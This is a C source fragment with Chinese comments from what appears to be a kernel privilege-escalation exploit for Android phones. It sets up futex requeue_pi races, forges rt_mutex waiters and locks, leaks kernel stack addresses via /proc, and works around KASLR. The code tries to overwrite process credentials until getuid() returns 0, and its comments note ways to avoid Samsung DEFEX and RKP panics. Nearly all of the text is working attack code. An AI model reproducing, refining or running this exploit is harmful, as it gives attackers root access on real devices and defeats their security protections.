    g_w_owns_bf = g_w_owns_m2 = g_w_queued = g_w_returned = 0; g_w_ret = 0;
    g_stamp_go = g_w_stamped = 0; g_stamp_ret = 0;
    g_hb_go = g_hb_started = g_hb_ret = g_hb_done = 0;
    g_stack_base = 0;

    pthread_create(&thW, NULL, w_thr, NULL);
    /* ★1972：`G12_FLOCK=<hex>` 直接指定假 rt_mutex 地址（必须是"全零且可写"区）
     * 依据参考实现 target_c1q.h 注释③：init_task.pi_waiters 全零最稳。
     * 指定后不再依赖 W 的栈泄漏（leak_own_stack）。*/
    {
        const char *_f = getenv("G12_FLOCK");
        const char *_r0 = getenv("G12_FLOCK_REL");
        if ((_f && _f[0]) || (_r0 && _r0[0])) {
            /* ★2280b：若要用 G12_R1_RIGHT_SB（需要真实栈地址），不能填假值 0x4000，
             * 否则 right = 0x4000+off 会指向未映射区（实测 fault 0x7d10）。 */
            if (!getenv("G12_R1_RIGHT_SB") && !getenv("G12_R1_PC_SB") && !getenv("G12_WAIT_LEAK"))
                g_stack_base = 0x4000;        /* 满足下面的非零判据，但不参与寻址 */
            printf("[flock] override, skip W stack requirement\n");
        }
    }
    for (i = 0; i < 3000 && !g_stack_base; i++) ms(1);
    if (!g_stack_base) { printf("[!] stage: W stack leak failed\n"); return 1; }
    {
        /* ★1973：**`G12_FLOCK_REL=<off>`** —— 相对 `g_text` 计算假锁地址。
         * KASLR slide 每次开机重随机 ⇒ 字面地址只在 slide=0 的那一次有效。*/
        const char *_f = getenv("G12_FLOCK");
        const char *_r = getenv("G12_FLOCK_REL");
        if (_r && _r[0])      g_fake_lock = g_text + (uint64_t)strtoull(_r, NULL, 0);
        else if (_f && _f[0]) g_fake_lock = (uint64_t)strtoull(_f, NULL, 0);
        else                  { const char *_fk = getenv("G12_FLOCK");        /* ★2388: 尊重 G12_FLOCK */
          if (_fk && _fk[0]) g_fake_lock = strtoull(_fk, NULL, 0);
          else               g_fake_lock = g_stack_base + 0x100; }
    }
    /* ★2280：G12_R1_RIGHT_SB=<off> —— right = g_stack_base + off
     * 用途：把某个 .bss 指针改成"指向我们自己涂过的栈"，写入值是已映射地址 ✓ */
    { const char *_rs = getenv("G12_R1_RIGHT_SB");
      if (_rs && _rs[0]) g_right = g_stack_base + (uint64_t)strtoull(_rs, NULL, 0); }
    /* ★2281：G12_R1_PC_SB=<off> —— pc = g_stack_base + off
     * 用途：让写入值本身是栈上的假结构体地址 ⇒ file_systems = pc 即指向我们的假结构体 */
    { const char *_ps = getenv("G12_R1_PC_SB");
      if (_ps && _ps[0]) g_pc = g_stack_base + (uint64_t)strtoull(_ps, NULL, 0); }
    { const char *_pc2 = getenv("G12_R1_PC_CUR");   /* A239: pc = g_cur + off */
      if (_pc2 && _pc2[0]) g_pc = g_cur + (uint64_t)strtoull(_pc2, NULL, 0); }
    { const char *_rc3 = getenv("G12_R1_RIGHT_CUR");   /* A244: right = g_cur + off（读通道指向 task 字段）*/
      if (_rc3 && _rc3[0]) g_right = g_cur + (uint64_t)strtoull(_rc3, NULL, 0); }
    { const char *_rc2 = getenv("G12_R1_RIGHT_CRED");   /* A239: right = fake cred carrier address */
      if (_rc2 && _rc2[0]) g_right = g_cred_addr; }
    { const char *_tsb = getenv("G12_TASK_SB");   /* \u2605A230: \u5fc5\u987b\u5728\u6808\u6cc4\u6f0f\u4e4b\u540e\u624d\u80fd\u7b97\uff08main \u91cc g_stack_base \u8fd8\u662f 0\uff09 */
      if (_tsb && _tsb[0]) g_task = g_stack_base + (uint64_t)strtoull(_tsb, NULL, 0); }
    g_zero_val  = g_stack_base + 0x200;
    g_zero_tgt  = g_stack_base + 0x208;
    g_lock = g_fake_lock;

    /* ★2601: G12_MIN_TOPOLOGY=1 —— 最小拓扑（方向 c）
     * 只保留 W + H_B，不创建 H/T1/T2
     * 目的：让 Bf 的 waiters 树里只有 H_B 的 waiter
     *       ⇒ rt_mutex_top_waiter(Bf) == H_B 的 waiter
     *       ⇒ task_blocks_on_rt_mutex 必调 rt_mutex_setprio
     *       ⇒ rb_erase_cached 必执行 ⇒ 100% 触发 */
    if (!getenv("G12_MIN_TOPOLOGY")) {
        pthread_create(&thH, NULL, h_thr, NULL);
        pthread_create(&thT1, NULL, t1_thr, NULL);
        pthread_create(&thT2, NULL, t2_thr, NULL);
    } else {
        printf("[min] G12_MIN_TOPOLOGY=1 —— 只创建 W + H_B\n");
    }
    pthread_create(&thHB, NULL, hb_thr, NULL);
    {   /* 2171: 把 W 的 tid 落盘，供独立 watcher 采样 */
        char _p[64]; int _f;
        snprintf(_p, sizeof _p, "%s", getenv("G12_TID_FILE") ? getenv("G12_TID_FILE") : "/data/local/tmp/gl_tid");
        _f = open(_p, O_WRONLY|O_CREAT|O_TRUNC, 0644);
        if (_f >= 0) { char _b[64]; int _n = snprintf(_b, sizeof _b, "%d %d\n", (int)g_tid_w, (int)g_tid_hb);
                       if (write(_f, _b, _n) > 0) fsync(_f); close(_f); }
    }

    waitv(&g_h_locked);   mark("w:h_locked");
    waitv(&g_w_owns_bf);  mark("w:w_owns_bf");
    waitv(&g_w_owns_m2);  mark("w:w_owns_m2");

    g_t2_go = 1; __sync_synchronize();
    waitv(&g_t2_owns_m1); mark("w:t2_owns_m1");
    ms(120);

    g_t1_go = 1; __sync_synchronize();
    ms(150);
    g_h_unlock = 1; __sync_synchronize();
    if (!waitms(&g_t1_owns_l, 3000)) { printf("[!] stage: T1 did not take L\n"); return 1; }
    ms(150);
    waitv(&g_t1_blocked_m1); mark("w:t1_blocked_m1");
    ms(250);

    g_w_queued = 1; __sync_synchronize();
    ms(getenv("G12_RQ_DELAY_MS") ? atoi(getenv("G12_RQ_DELAY_MS")) : 250);   /* ★A424: requeue 延迟可配 */
    r1 = cmp_requeue_pi(&g_fs->L2, &g_fs->L);
    /* every exit after the dance drops this stage's dangling pi_blocked_on
     * (stage_cleanup is a no-op while W is still inside the wait) */
    { char _b[96]; snprintf(_b, sizeof _b, "rq1=%d w_ret=%d w_retd=%d dt0=%llu dtw=%llu",
                            r1, g_w_ret, g_w_returned,
                            (g_t0_ms ? now_ms() - g_t0_ms : 0ULL),
                            (g_t_wq ? now_ms() - g_t_wq : 0ULL)); mark(_b); }
    if (r1 != -EDEADLK) { printf("[!] stage: requeue#1=%d\n", r1); ms(200); stage_cleanup(g_fs);
        if (getenv("G12_NO_EXIT")) { mark("park:no-exit-rq1"); for (;;) __asm__ __volatile__("yield" ::: "memory"); }
        return 1; }
    if (getenv("G12_PROC_LEAK")) {   /* ★A347: 此刻 W 正阻塞在 futex ⇒ /proc/<tid>/syscall 的第 8 个字段是内核 sp
                                      *   base = sp & ~0x3fff ⇒ 比 perf 采样可靠得多 */
        char _pn[64], _bb[256]; int _f, _n = 0;
        snprintf(_pn, sizeof _pn, "/proc/self/task/%d/syscall", (int)g_tid_w);
        _f = open(_pn, O_RDONLY);
        if (_f >= 0) { _n = (int)read(_f, _bb, sizeof _bb - 1); close(_f); }
        if (_n > 0) {
            unsigned long _v[10]; int _c = 0; char *_pp = _bb; _bb[_n] = 0;
            while (_c < 9 && *_pp) { char *_ee; _v[_c] = strtoul(_pp, &_ee, 16);
                if (_ee == _pp) break; _pp = _ee; while (*_pp == ' ') _pp++; _c++; }
            if (_c >= 8) {
                uint64_t _sp = (uint64_t)_v[7], _base = _sp & ~0x3fffULL;
                char _m[112]; snprintf(_m, sizeof _m, "proc-leak sp=%llx base=%llx",
                                       (unsigned long long)_sp, (unsigned long long)_base); mark(_m);
                if (getenv("G12_PROC_BASE")) g_stack_base = _base;
            } else mark("proc-leak short");
        } else mark("proc-leak unreadable");
    }


    /* 2011: G12_SKIP_RQ2=1 — do NOT wake W; keep it blocked so the trigger
     * walks a LIVE waiter (no paint). Used only to test whether the chain
     * reaches rt_mutex_dequeue at all. */
    if (getenv("G12_WAKE_L2")) {           /* ★A194: 普通 FUTEX_WAKE ⇒ handle_early_requeue_pi_wakeup 提前返回，
                                            *        不动 pbo、不 restart、弹掉 futex 栈帧 */
        int _wr = fut(&g_fs->L2, FUTEX_WAKE | FUTEX_PRIVATE_FLAG, 1, NULL, NULL, 0);
        { char _b[64]; snprintf(_b, sizeof _b, "wake-l2 rc=%d", _wr); mark(_b); }
    }
    if (getenv("G12_SIG_KILL")) {          /* ★A190: 用信号让 W 的 futex 返回（不清 pbo），不做 RQ2 */
        struct sigaction sk; memset(&sk, 0, sizeof sk);
        sk.sa_sigaction = gl_sig; sk.sa_flags = SA_SIGINFO; sigemptyset(&sk.sa_mask);
        sigaction(SIGUSR2, &sk, NULL);
        { long kr = syscall(SYS_tgkill, getpid(), (int)g_tid_w, SIGUSR2);
          char _b[64]; snprintf(_b, sizeof _b, "sig-kill tid=%d ret=%ld", (int)g_tid_w, kr); mark(_b); }
    }
    if (!getenv("G12_SIG_KILL") && !getenv("G12_SKIP_RQ2") && !getenv("G12_WAKE_L2")) {
    g_fs->L = 0; __sync_synchronize();
    ms(50);
    r2 = cmp_requeue_pi(&g_fs->L2, &g_fs->L);
    (void)r2;
    if (!waitms(&g_w_returned, 3000)) { printf("[!] stage: W did not return\n"); stage_cleanup(g_fs);
        if (getenv("G12_NO_EXIT")) { mark("park:no-exit-wret"); for (;;) __asm__ __volatile__("yield" ::: "memory"); }
        return 2; }

    if (!getenv("G12_T2_FOREVER") && !waitms(&g_t2_done, T2_TIMEOUT_MS + 3000)) { printf("[!] stage: T2 timeout\n"); stage_cleanup(g_fs);
        if (getenv("G12_NO_EXIT")) { mark("park:no-exit-t2"); for (;;) __asm__ __volatile__("yield" ::: "memory"); }
        return 2; }
    /* 2022: G12_T2_EXTRA_MS — extra settle time after T2 left, so its waiter is
     * really removed from W->pi_waiters before H_B triggers (§二〇二一). */
    if (getenv("G12_T2_EXTRA_MS")) ms(atoi(getenv("G12_T2_EXTRA_MS")));

    {   /* 2172: 通知 watcher：即将 stamp */
        const char *_gf = getenv("G12_GO_FILE");
        const char *pf = (_gf && _gf[0]) ? _gf : "/data/local/tmp/gl_go";
        int f = open(pf, O_WRONLY|O_CREAT|O_TRUNC, 0644);
        if (f >= 0) { if (write(f, "1", 1) > 0) fsync(f); close(f); }
    }
    /* ★A674: cred 泄漏必须发生在**盖章之前** —— 否则盖章时 g_my_cred==0，
     * LEAFZERO 分支不匹配、落到默认靶(in et6_protos，不可写段) ⇒ 写入即 panic。
     * 这正是"LEAF_X8 后进程立刻死"和"leafzero 从不执行"的共同原因。*/
    if (getenv("G12_WATCH_UID")) {   /* ★A675: 触发前武装看门狗 */
        pthread_t _tw; if (pthread_create(&_tw, 0, uid_watch_thr, 0) == 0) mark("uid-watch-start");
    }
    if (getenv("G12_LEAK_X8_EARLY")) {
        uint64_t _c0 = leak_cred_x8();
        { char _m[112]; snprintf(_m, sizeof _m, "x8-early %s cred=%llx",
              _c0 ? "ok" : "FAIL", (unsigned long long)_c0); mark(_m); }
    }
    meas_start();                    /* 2169: 只覆盖 stamp 这一次 syscall */
    g_stamp_go = 1; __sync_synchronize();
    if (getenv("G12_STAMP_MAIN")) {          /* 2159: 由 main(requeuer) 执行涂写 */
        mark("stamp-main-start");
        stamp_waiter();
        g_w_stamped = 1; __sync_synchronize();
        mark("stamp-main-done");
    }
    if (!waitms(&g_w_stamped, getenv("G12_STAMP_WAIT_MS") ? atoi(getenv("G12_STAMP_WAIT_MS")) : 20000)) { printf("[!] stage: W did not stamp\n"); stage_cleanup(g_fs);
        if (getenv("G12_NO_EXIT")) { mark("park:no-exit-stamp"); for (;;) __asm__ __volatile__("yield" ::: "memory"); }
        return 2; }
    if (getenv("G12_PS_MARK")) { char _b[144]; snprintf(_b, sizeof _b,
        "ps bits=%llx waiter=%llx lk=%llx tgt=%llx ret=%d L0=%d",
        g_ps_bits, g_ps_waiter, g_ps_lk, g_ps_tgt, g_ps_ret, getenv("G12_PS_L0") ? 1 : 0); mark(_b); }
    if (getenv("G12_STAMP_FX2")) {   /* ★A293: 触发前只需等喷涂完成 */
        if (!waitms(&g_w_stamped, getenv("G12_STAMP_WAIT_MS") ? atoi(getenv("G12_STAMP_WAIT_MS")) : 20000)) mark("fx2-wait-stamped TIMEOUT");
        else mark("fx2-stamped ok");
    }
    if (getenv("G12_FX1_VERIFY")) {   /* ★A291: 等 W 喷涂完成再触发（否则链读到未喷涂的锁/waiter） */
        if (!waitms(&g_w_stamped, getenv("G12_STAMP_WAIT_MS") ? atoi(getenv("G12_STAMP_WAIT_MS")) : 20000)) mark("fx1-wait-stamped TIMEOUT");
        else mark("fx1-stamped ok");
    }
    if (getenv("G12_WALK_SCHED") && !g_cur) { mark("skip-walk g_cur=0"); }
    else if (getenv("G12_WALK_SCHED")) {     /* ★A166: 用 sched_setattr 驱 walk（A224: g_cur=0 禁止触发） */
        struct { unsigned int size, policy; unsigned long long flags;
                 int nice; unsigned int priority;
                 unsigned long long rt, dl, period; } sa;
        memset(&sa, 0, sizeof sa);
        sa.size = (unsigned int)sizeof sa; sa.policy = 3;      /* SCHED_BATCH */
        sa.nice = getenv("G12_WALK_NICE") ? atoi(getenv("G12_WALK_NICE")) : 19;
        errno = 0;
        long wr2 = syscall(274 /*sched_setattr*/, (int)g_tid_w, &sa, 0);
        { char _b[80]; snprintf(_b, sizeof _b, "walk-sched tid=%d ret=%ld errno=%d nice=%d",
                                (int)g_tid_w, wr2, errno, sa.nice); mark(_b); }
        printf("[walk] sched_setattr tid=%d ret=%ld errno=%d\n", (int)g_tid_w, wr2, errno);
        fflush(stdout);
    }
    if (getenv("G12_FX1_VERIFY")) {   /* ★A290: 读 W 的 comm —— NULL 写 task->comm 后应变空 */
        char _p2[64]; int _f2; snprintf(_p2, sizeof _p2, "/proc/self/task/%d/comm", (int)g_tid_w);
        _f2 = open(_p2, O_RDONLY);
        if (_f2 >= 0) { char _c[64]; int _n = (int)read(_f2, _c, sizeof _c - 1);
            if (_n > 0) { _c[_n] = 0; { char _b[96]; snprintf(_b, sizeof _b, "comm='%s'", _c); mark(_b); } }
            close(_f2); }
        else mark("comm unreadable");
    }
    if (getenv("G12_FX1_VERIFY")) {   /* ★A289: 直接读 /proc/sys/kernel/panic_on_oops 验证 NULL 写 */
        int fd9 = open("/proc/sys/kernel/panic_on_oops", O_RDONLY);
        if (fd9 >= 0) { char b9[32]; int n9 = (int)read(fd9, b9, sizeof b9 - 1);
            if (n9 > 0) { b9[n9] = 0; { char _b[64]; snprintf(_b, sizeof _b, "panic_on_oops='%s'", b9); mark(_b); } }
            close(fd9);
        } else { mark("panic_on_oops unreadable"); }
    }
    if (getenv("G12_FX1_VERIFY")) {   /* A283: 验证 dac_mmap_min_addr 被清 0 ⇒ mmap(0) 应成功 */
        void *m0; errno = 0;
        m0 = mmap((void *)0, 0x1000, PROT_READ | PROT_WRITE,
                  MAP_PRIVATE | MAP_ANONYMOUS | MAP_FIXED, -1, 0);
        { char _b[96]; snprintf(_b, sizeof _b, "fx1-verify mmap0=%p errno=%d", m0, errno); mark(_b); }
        if (m0 != MAP_FAILED) { *(volatile int *)0x100 = 0x1234; mark("fx1-verify WROTE@0x100"); }
    }
    if (getenv("G12_GDB_PAUSE")) {   /* ★A375: 给 gdb 留注入窗口 */
        printf("[pause] ready addr=%p\n", (void *)&g_pause_go); fflush(stdout);
        { for (;;) { if (g_pause_go) break; __asm__ __volatile__("yield" ::: "memory"); } }
        printf("[pause] released\n"); fflush(stdout);
    }
    if (getenv("G12_TRIG_THREAD")) {
        /* ★A591: 把 main（取证方）放到与触发线程**不同的** CPU —— 链若在触发线程上挂死，
         * 其他 CPU 仍能运行，取证就能落盘。 */
        if (getenv("G12_PIN_CPU")) pin_cpu(3);
        /* ★A580: 独立线程触发；main 等 write 落地后自己 getuid 取证 */
        pthread_t _th2;
        if (pthread_create(&_th2, 0, trig_thread_fn, 0) == 0) {
            int _k3;
            mark("trig-thread-start");
            __sync_synchronize(); g_trig_go = 1;
            { int _w9; for (_w9 = 0; _w9 < 200000 && !g_trig_done; _w9++) __asm__ __volatile__("yield" ::: "memory"); }
            /* ★A595: **先**读 uid（纯 syscall，不走 LSM），命中 0 就立刻冻结 ——
             * 因为此时 cred->security=NULL，任何 open/write 都会让内核在 SELinux 里崩掉。 */
            { int _u1 = (int)syscall(SYS_getuid);
              if (g_ev) { g_ev[6] = 0x47530000u | ((unsigned)_u1 & 0xffffu); g_ev[7] = 0x52454143u; __sync_synchronize(); }
              if (_u1 == 0) {
                  if (g_ev) g_ev[2] = 0x47530000u;   /* uid=0 已证实 */
                  for (;;) { long _k3; for (_k3 = 0; _k3 < 2000000; _k3++) __asm__ __volatile__("yield" ::: "memory"); }
              } }
            __sync_synchronize(); g_verify_go = 1;   /* ★A586: 放行 W 自己取证（仅在 uid 未变时） */
            { char _bt[96]; snprintf(_bt, sizeof _bt, "trig-ret=%d errno=%d done=%d",
                g_trig_ret, g_trig_errno, g_trig_done); mark(_bt); }
            /* ★A642: 进程内自证 —— 读自己的 comm（/proc/thread-self/comm，指向调用线程）。
             * comm 靶落地 ⇒ 本线程 comm 被写成指针字节 ⇒ 这一行会带出非可打印内容。
             * 好处：不依赖外部扫描时序，也不会被"设备随后挂掉"抹掉判据。*/
            if (getenv("G12_COMM_SELF_CHECK")) {
                int _cf = open("/proc/thread-self/comm", O_RDONLY);
                char _cc[64]; int _cn = -1;
                if (_cf >= 0) { _cn = (int)read(_cf, _cc, sizeof _cc - 1); close(_cf); }
                if (_cn > 0) { int _z; _cc[_cn] = 0;
                    for (_z = 0; _z < _cn; _z++) if (_cc[_z] == '\n') _cc[_z] = 0;
                    { char _cm[128]; snprintf(_cm, sizeof _cm, "selfcomm=[%s] n=%d", _cc, _cn); mark(_cm); } }
                else mark("selfcomm-read-fail");
            }
            /* ★A594: 先存 mmap；若 uid 已是 0，则**停止一切系统调用**，改纯自旋（交给外部读文件/读 /proc） */
            { int _u0 = (int)syscall(SYS_getuid);
              if (g_ev) { g_ev[2] = 0x47530000u | ((unsigned)_u0 & 0xffffu); g_ev[3] = 0x4d41494eu; __sync_synchronize(); }
              if (_u0 == 0) {
                  if (getenv("G12_WAITER_OFF")) g_waiter_off = strtoul(getenv("G12_WAITER_OFF"), NULL, 0);
    if (getenv("G12_MMAP_EV")) {
                      for (;;) { long _k2; for (_k2 = 0; _k2 < 2000000; _k2++) __asm__ __volatile__("yield" ::: "memory"); }
                  }
              }
              { char _b0[96]; snprintf(_b0, sizeof _b0, "fv-first=%d (0=SUCCESS)", _u0); mark(_b0); } }
            /* ★A642b: 主线程自证 —— /proc/self/comm 是**线程组 leader（主线程）**的 comm。
             * 若 g_task 指的是主线程的 task_struct，则 comm 靶落地后这里会变成非可打印内容。*/
            if (getenv("G12_COMM_SELF_CHECK")) {
                int _cf2 = open("/proc/self/comm", O_RDONLY);
                char _cc2[64]; int _cn2 = -1;
                if (_cf2 >= 0) { _cn2 = (int)read(_cf2, _cc2, sizeof _cc2 - 1); close(_cf2); }
                if (_cn2 > 0) { int _z2; _cc2[_cn2] = 0;
                    for (_z2 = 0; _z2 < _cn2; _z2++) if (_cc2[_z2] == '\n') _cc2[_z2] = 0;
                    { char _cm2[128]; snprintf(_cm2, sizeof _cm2, "maincomm=[%s] n=%d", _cc2, _cn2); mark(_cm2); } }
            if (getenv("G12_COMM_SELF_CHECK")) {   /* ★A669: W 线程的 comm */
                char _pw[64]; int _fw; snprintf(_pw, sizeof _pw, "/proc/self/task/%d/comm", (int)g_tid_w);
                _fw = open(_pw, O_RDONLY);
                if (_fw >= 0) { char _cw[64]; int _nw = (int)read(_fw, _cw, sizeof _cw - 1); close(_fw);
                    if (_nw > 0) { int _zw; _cw[_nw] = 0;
                        for (_zw = 0; _zw < _nw; _zw++) if (_cw[_zw] == '\n') _cw[_zw] = 0;
                        { char _mw[128]; snprintf(_mw, sizeof _mw, "wcomm=[%s] n=%d", _cw, _nw); mark(_mw); } } } }
                else mark("maincomm-read-fail");
            }
            { int _n5, _hit = -1, _first = -1;
              /* ★A662: 取证循环可拉长（G12_FV_LONG）—— 落地后进程需要活着，外部扫描才读得到 comm */
              { int _lim = getenv("G12_FV_LONG") ? 400000000 : 4000;
              for (_n5 = 0; _n5 < _lim; _n5++) {
                  int _u = (int)syscall(SYS_getuid);
                  if (_first < 0) _first = _u;
                  if (_u == 0) { _hit = _n5; break; }
              } }
              { char _b5[112];
                if (_hit >= 0) snprintf(_b5, sizeof _b5, "fv-HIT getuid=0 at iter=%d", _hit);
                else snprintf(_b5, sizeof _b5, "fv-done first=%d iters=%d nohit", _first, _n5);
                mark(_b5); }
            }
        } else mark("trig-thread-create-fail");
        if (getenv("G12_NO_EXIT")) { for (;;) __asm__ __volatile__("yield" ::: "memory"); }
    }
    /* ★A574: CLEAN1/MCAST 载体不设 g_ps_bits，这里必须放行，否则永远 trig-skip-no-spray */
    if (getenv("G12_TRIG_N") && !g_ps_bits && !getenv("G12_CLEAN1")) {   /* ★A524: 喷涂没落地就别触发 */
        mark("trig-skip-no-spray");
    } else if (getenv("G12_TRIG_N")) {   /* ★A310: 边喷涂边触发 —— 反复 sched_setattr，抢 TOCTOU 窗口 */
        int _m = atoi(getenv("G12_TRIG_N")), _i; struct { unsigned int size, policy;
             unsigned long long flags; int nice; unsigned int priority;
             unsigned long long rt, dl, period; } _sa3;
        for (_i = 0; _i < _m; _i++) {
            memset(&_sa3, 0, sizeof _sa3);
            _sa3.size = (unsigned int)sizeof _sa3; _sa3.policy = 3;
            _sa3.nice = getenv("G12_WALK_NICE") ? atoi(getenv("G12_WALK_NICE")) : 19;
            syscall(274, (int)g_tid_w, &_sa3, 0);
            ms(2);
        }
        if (getenv("G12_FX2_UID")) {   /* ★A336: cred 换掉后 main **一个 syscall 都不能再发**（DEFEX 会比对凭据并 RKP panic）
                                        * ⇒ 先放行 W 补喷、等它就绪，只调一次 getuid()，然后纯自旋 */
            int _i2; g_fx2_go = 1; __sync_synchronize();
            for (_i2 = 0; _i2 < 3000 && !g_fx2_ok; _i2++) { long _k2; for (_k2 = 0; _k2 < 20000; _k2++) __asm__ __volatile__("yield" ::: "memory"); }
            if (getenv("G12_FX_TWO_ERASE")) {   /* ★A366: 第二次 erase —— NULL 写 fake_cred+4 ⇒ uid=0 */
                int _i5; struct { unsigned int size, policy; unsigned long long flags; int nice;
                       unsigned int priority; unsigned long long rt, dl, period; } _sa4;
                g_fx2_go2 = 1; __sync_synchronize();
                for (_i5 = 0; _i5 < 3000 && !g_fx2_ok2; _i5++) { long _k5; for (_k5 = 0; _k5 < 20000; _k5++) __asm__ __volatile__("yield" ::: "memory"); }
                memset(&_sa4, 0, sizeof _sa4);
                _sa4.size = (unsigned int)sizeof _sa4; _sa4.policy = 3;
                _sa4.nice = getenv("G12_WALK_NICE") ? atoi(getenv("G12_WALK_NICE")) : 19;
                syscall(274, (int)g_tid_w, &_sa4, 0);
            }
            g_fx2_uid = -4242;   /* ★A343: 不再 syscall（DEFEX 在 syscall 入口就检查）；由 W 读 /proc 取证 */
            __sync_synchronize();
            for (;;) __asm__ __volatile__("yield" ::: "memory");
        }
        { char _b[64]; snprintf(_b, sizeof _b, "trig-loop n=%d done", _m); mark(_b); }
        if (getenv("G12_HIJACK")) {   /* ★A574: 触发后发回环 IPv6 UDP，让内核解引用 inet6_protos[17]->handler */
            int _s6 = socket(AF_INET6, SOCK_DGRAM, 0);
            int _c6 = -1, _w6 = -1; char _m6[4] = { 'x', 0, 0, 0 };
            if (_s6 >= 0) {
                struct sockaddr_in6 _a6; memset(&_a6, 0, sizeof _a6);
                _a6.sin6_family = AF_INET6; _a6.sin6_port = htons(5555);
                memcpy(&_a6.sin6_addr, &in6addr_loopback, sizeof(in6addr_loopback));
                _c6 = connect(_s6, (struct sockaddr *)&_a6, sizeof _a6);
                if (_c6 == 0) _w6 = (int)send(_s6, _m6, 1, 0);
            }
            { char _b6[96]; snprintf(_b6, sizeof _b6, "hijack-tx s=%d c=%d w=%d", _s6, _c6, _w6); mark(_b6); }
        }
        if (getenv("G12_FX4_VERIFY")) {   /* ★A404: cred 应已换成 fake（uid=0, euid=2000）⇒ 直接 getuid */
            int u4 = (int)syscall(SYS_getuid);
            { char _b4[80]; snprintf(_b4, sizeof _b4, "fx4 getuid=%d (0=SUCCESS)", u4); mark(_b4); }
            for (;;) __asm__ __volatile__("yield" ::: "memory");
        }
        if (getenv("G12_COMM_MARK"))   /* ★A565: 触发后再 syscall（open/read/mark）会被 DEFEX 抓到 ⇒ RKP panic；
                                        * 默认关闭，只有调试时才开 */
        { int _f3 = open("/proc/self/comm", O_RDONLY);   /* ★A323: main 自己的 comm（g_task 通常就是 main） */
          if (_f3 >= 0) { char _c3[64]; int _n3 = (int)read(_f3, _c3, sizeof _c3 - 1);
              if (_n3 > 0) { _c3[_n3] = 0; { char _b[96]; snprintf(_b, sizeof _b, "comm_self='%s'", _c3); mark(_b); } }
              close(_f3); } }
        if (getenv("G12_COMM_MARK"))
        { char _p2[64]; int _f2; snprintf(_p2, sizeof _p2, "/proc/self/task/%d/comm", (int)g_tid_w);
          _f2 = open(_p2, O_RDONLY);
          if (_f2 >= 0) { char _c[64]; int _n = (int)read(_f2, _c, sizeof _c - 1);
              if (_n > 0) { _c[_n] = 0; { char _b[96]; snprintf(_b, sizeof _b, "comm2='%s'", _c); mark(_b); } }
              close(_f2); } }
    }
    if (getenv("G12_PARK_AFTER_TRIG")) {   /* ★A565: 触发后 main 立即纯自旋，绝不 syscall（保护已交换的 cred） */
        mark("pre-park-after-trig");
        for (;;) __asm__ __volatile__("yield" ::: "memory");
    }
    if (getenv("G12_STAMP_FX2")) {   /* ★A293: 触发已发生 ⇒ 让 W 报 getuid()（此时 cred 应已换成 fake） */
        g_fx2_go = 1; __sync_synchronize();
        { int i2; for (i2 = 0; i2 < 300 && g_fx2_uid == -12345; i2++) ms(10); }
        { char _b[112]; snprintf(_b, sizeof _b, "fx2 uid=%d bits=%llx cred=%llx",
              (int)g_fx2_uid, (unsigned long long)g_fx2_bits, (unsigned long long)g_fx2_cred); mark(_b); }
    }
    { char _b[80]; snprintf(_b, sizeof _b, "stamp-done ret=%d rr=%d errno=%d off=0x%x lock=%llx",
                            g_stamp_ret, g_stamp_rr, g_stamp_errno, g_soff_base,
                            (unsigned long long)g_lock); mark(_b); }
    if (getenv("G12_PARK_FOREVER")) {   /* ★A452: 永不退出 —— 进程一旦退出就会 __fput(g_sock) 卡死 180s ⇒ 内核 panic */
        mark("park-forever");
        for (;;) __asm__ __volatile__("yield" ::: "memory");
    }
    if (getenv("G12_PARK_AFTER_WRITE")) {   /* ★A393: 写完后驻留，供外部读取验证（避开退出路径的延迟崩） */
        mark("park-after-write");
        for (;;) __asm__ __volatile__("yield" ::: "memory");
    }
    if (getenv("G12_SKIP_TRIGGER"))   /* ★A177: 只让 sched_setattr 驱 walk，跳过 H_B 触发 */ {   /* ★2605: QEMU 里必须跑 trigger，禁用此早退 */ meas_stop(); mark("no-trigger: exiting"); return 0; }
    { char _p[64]; int _fd; snprintf(_p, sizeof _p, "/proc/self/task/%d", (int)g_tid_w);
      _fd = open(_p, O_RDONLY);
      mark(_fd >= 0 ? "W_alive=1" : "W_alive=0");
      if (_fd >= 0) close(_fd); }
    /* 2087: 降低 T2 的优先级（降低不需要特权），使 H_B 成为 W->pi_waiters 的最左 */
    if (getenv("G12_T2_NICE")) {
        int r = setpriority(PRIO_PROCESS, (id_t)g_tid_t2, atoi(getenv("G12_T2_NICE")));
        { char _b[64]; snprintf(_b, sizeof _b, "t2nice=%d ret=%d errno=%d",
                                atoi(getenv("G12_T2_NICE")), r, errno); mark(_b); }
    }
    }

    {
        int r = setpriority(PRIO_PROCESS, (id_t)g_tid_hb,
                            getenv("G12_HB_NICE") ? atoi(getenv("G12_HB_NICE")) : -10);
        (void)r;
    }

    {
        char _b[80];
        snprintf(_b, sizeof _b, "pre-trigger pc=0x%llx rt=0x%llx lf=0x%llx tk=0x%llx",
                 (unsigned long long)g_pc, (unsigned long long)g_right,
                 (unsigned long long)g_lock, (unsigned long long)g_task);
        mark(_b);
    }
    ms(getenv("G12_PRETRIG_MS") ? atoi(getenv("G12_PRETRIG_MS")) : 30);   /* let the log writer flush: the marks around the trigger are
               * the only death-window evidence */
    g_hb_go = 1; __sync_synchronize();
    /* 2012: report whether H_B actually BLOCKED on Bf.
     * ret==0 & done==1 quickly => Bf was FREE => W never owned it (trigger is void). */
    { int _w; for (_w = 0; _w < 50 && !g_hb_done; _w++) ms(1);
      { char _b[64]; snprintf(_b, sizeof _b, "hb done=%d ret=%d", g_hb_done, g_hb_ret); mark(_b); } }
    mark("post-go");
    /* H_B blocks in futex_lock_pi(Bf) forever (Bf stays owned by W); the
     * rb_erase_cached write happens synchronously inside that call as soon
     * as H_B is scheduled, well within this window.  Do not join H_B. */
    ms(300);
    /* ★2509 (mi10 对齐): 成功路径**不调用** stage_cleanup。
     * mi10 原文："No stage_cleanup on the success path: W's kernel stack must
     * stay pristine." 原因：stage_cleanup 内部 dangle_drop() 会做 lock_pi_to()
     * （futex syscall），每压一层内核栈帧都会越过 WAITER_DEPTH(0x328)，
     * **覆盖刚 stamp 的 waiter** ⇒ 内核之后遍历到被破坏的 waiter ⇒ 崩/挂死。
     * 需要清理时用 G12_DO_CLEANUP=1 显式开启。 */
    if (getenv("G12_DO_CLEANUP")) stage_cleanup(g_fs);
    return 0;
}

/* ---------------- main ---------------------------------------------- */

static void show_ids(const char *tag)
{
    printf("[%s] uid=%d euid=%d gid=%d egid=%d\n", tag,
           (int)getuid(), (int)geteuid(), (int)getgid(), (int)getegid());
}


/* ★ A156: 固定用户页 —— 用于验证内核对用户页的可访问性（PAN）并读回 [7] 写入的 waiter 指针 */
#define GL_FAKE_ADDR 0x2000000000UL
static unsigned long *g_fake;
